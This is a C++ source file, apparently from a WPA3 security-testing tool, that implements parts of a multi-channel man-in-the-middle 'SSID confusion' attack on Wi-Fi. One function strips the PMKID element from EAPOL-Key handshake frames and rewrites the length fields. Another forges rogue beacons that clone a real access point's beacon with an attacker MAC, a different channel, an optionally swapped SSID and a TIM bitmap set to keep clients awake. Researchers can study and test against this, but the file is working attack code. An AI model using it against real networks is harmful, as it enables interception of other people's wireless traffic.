#include "attacks/mc_mitm/ssid_confusion/ssid_helper.h"
#include <cstring>
#include "attacks/mc_mitm/client_state.h"
#include "attacks/mc_mitm/mc_mitm.h"
#include "net_parser/byte_order.h"
#include "net_parser/dot11/ie.h"
#include "net_parser/dot11/mgmt.h"
#include "net_parser/eap_defs.h"
#include "net_parser/kde_defs.h"

namespace wpa3_tester::ssid_confusion {
using namespace std;

bool strip_pmkid_kde(frame_raw_t &raw) { //TODO move to helpers in KDE in net_parser
	using namespace eap;
	using namespace kde;
	const auto snap_hdr = llc_snap::to_bytes(llc_snap::HDR_EAPOL);
	const auto snap = ranges::search(raw, snap_hdr).begin();
	if(snap == raw.end()) { return false; }
	const size_t eapol_off = static_cast<size_t>(snap - raw.begin()) + snap_hdr.size();
	if(raw.size() < eapol_off + sizeof(EapolKeyFixed)) { return false; }
	if(raw[eapol_off + offsetof(EapolHeader, type)] != EAPOL_KEY) { return false; }
	const size_t kdlen_off = eapol_off + offsetof(EapolKeyFixed, key_data_length);
	const auto kdlen = byte_order::load_be<uint16_t>(raw, kdlen_off);
	if(kdlen < PMKID_KDE_SIZE || raw.size() < eapol_off + sizeof(EapolKeyFixed) + kdlen) { return false; }
	const size_t pktlen_off = eapol_off + offsetof(EapolHeader, body_length);
	const auto pktlen = byte_order::load_be<uint16_t>(raw, pktlen_off);
	if(pktlen < PMKID_KDE_SIZE) { return false; }
	constexpr auto pmkid_kde = make_pmkid_kde();
	const auto kd_begin = raw.begin() + static_cast<ptrdiff_t>(eapol_off + sizeof(EapolKeyFixed));
	const auto kd_end = kd_begin + kdlen;
	const auto kde_it = std::search(kd_begin, kd_end, pmkid_kde.begin(), pmkid_kde.begin() + KDE_HDR_SIZE);
	if(kde_it == kd_end) { return false; }
	raw.erase(kde_it, kde_it + PMKID_KDE_SIZE);
	byte_order::store_be<uint16_t>(raw, kdlen_off, static_cast<uint16_t>(kdlen - PMKID_KDE_SIZE));
	byte_order::store_be<uint16_t>(raw, pktlen_off, static_cast<uint16_t>(pktlen - PMKID_KDE_SIZE));
	return true;
}

frame_raw_t SsidConfusion::make_confused_beacon(
	const frame_raw_t &real, const MacAddr &rogue_mac, const Channel &rogue_ch, const optional<string> &confused_ssid) {
	if(real.size() < sizeof(dot11::MgmtHdr) + sizeof(dot11::BeaconFixed)) { return {}; }
	const auto *real_hdr = reinterpret_cast<const dot11::MgmtHdr *>(real.data());
	constexpr size_t fixed_off = sizeof(dot11::MgmtHdr);
	constexpr size_t ie_start = fixed_off + sizeof(dot11::BeaconFixed);
	const uint8_t *ies = real.data() + ie_start;
	const size_t ies_len = real.size() - ie_start;
	dot11::MgmtHdr hdr{};
	hdr.fc = { dot11::make_fc0(dot11::TYPE_MGMT, dot11::MGMT_BEACON), 0 };
	hdr.addr1 = real_hdr->addr1;
	hdr.addr2 = rogue_mac;
	hdr.addr3 = rogue_mac;
	frame_raw_t out;
	out.reserve(real.size());
	out.resize(sizeof(hdr) + sizeof(dot11::BeaconFixed));
	memcpy(out.data(), &hdr, sizeof(hdr));
	memcpy(out.data() + fixed_off, real.data() + fixed_off, sizeof(dot11::BeaconFixed));
	const bool is_24ghz = rogue_ch.band == WifiBand::BAND_2_4;
	dot11::foreach_ie(ies, ies_len, [&](const uint8_t tag, const std::span<const uint8_t> data) {
		const size_t pos = out.size();
		if(tag == static_cast<uint8_t>(dot11::IE_SSID) && confused_ssid) {
			const size_t new_len = min(confused_ssid->size(), dot11::SSID_MAX_LEN);
			out.push_back(tag);
			out.push_back(static_cast<uint8_t>(new_len));
			out.insert(out.end(),
				reinterpret_cast<const uint8_t *>(confused_ssid->data()),
				reinterpret_cast<const uint8_t *>(confused_ssid->data()) + new_len);
		} else if(is_24ghz &&
			(tag == static_cast<uint8_t>(dot11::IE_VHT_OPERATION) || tag == static_cast<uint8_t>(dot11::IE_VHT_CAPS))) {
			// VHT IEs are invalid on 2.4 GHz
		} else {
			out.push_back(tag);
			out.push_back(static_cast<uint8_t>(data.size()));
			out.insert(out.end(), data.begin(), data.end());
			if((tag == static_cast<uint8_t>(dot11::IE_DS_PARAM_SET) ||
				   tag == static_cast<uint8_t>(dot11::IE_HT_OPERATION)) &&
				data.size() >= 1) {
				out[pos + dot11::IE_HDR_SIZE] = rogue_ch.ch_num;
			} else if(tag == static_cast<uint8_t>(dot11::IE_TIM) && data.size() >= 4) {
				// TIM bitmap 0xFF: signals pending traffic for all STAs -> keeping clients awake (on PS-Poll)
				//FIXME its only fallback? - not correct solution, but client will be awake for longer time
				fill(out.begin() + static_cast<ptrdiff_t>(pos + dot11::IE_HDR_SIZE + 3),
					out.begin() + static_cast<ptrdiff_t>(pos + dot11::IE_HDR_SIZE + data.size()),
					uint8_t{ 0xFF });
			}
		}
	});
	return out;
}
}
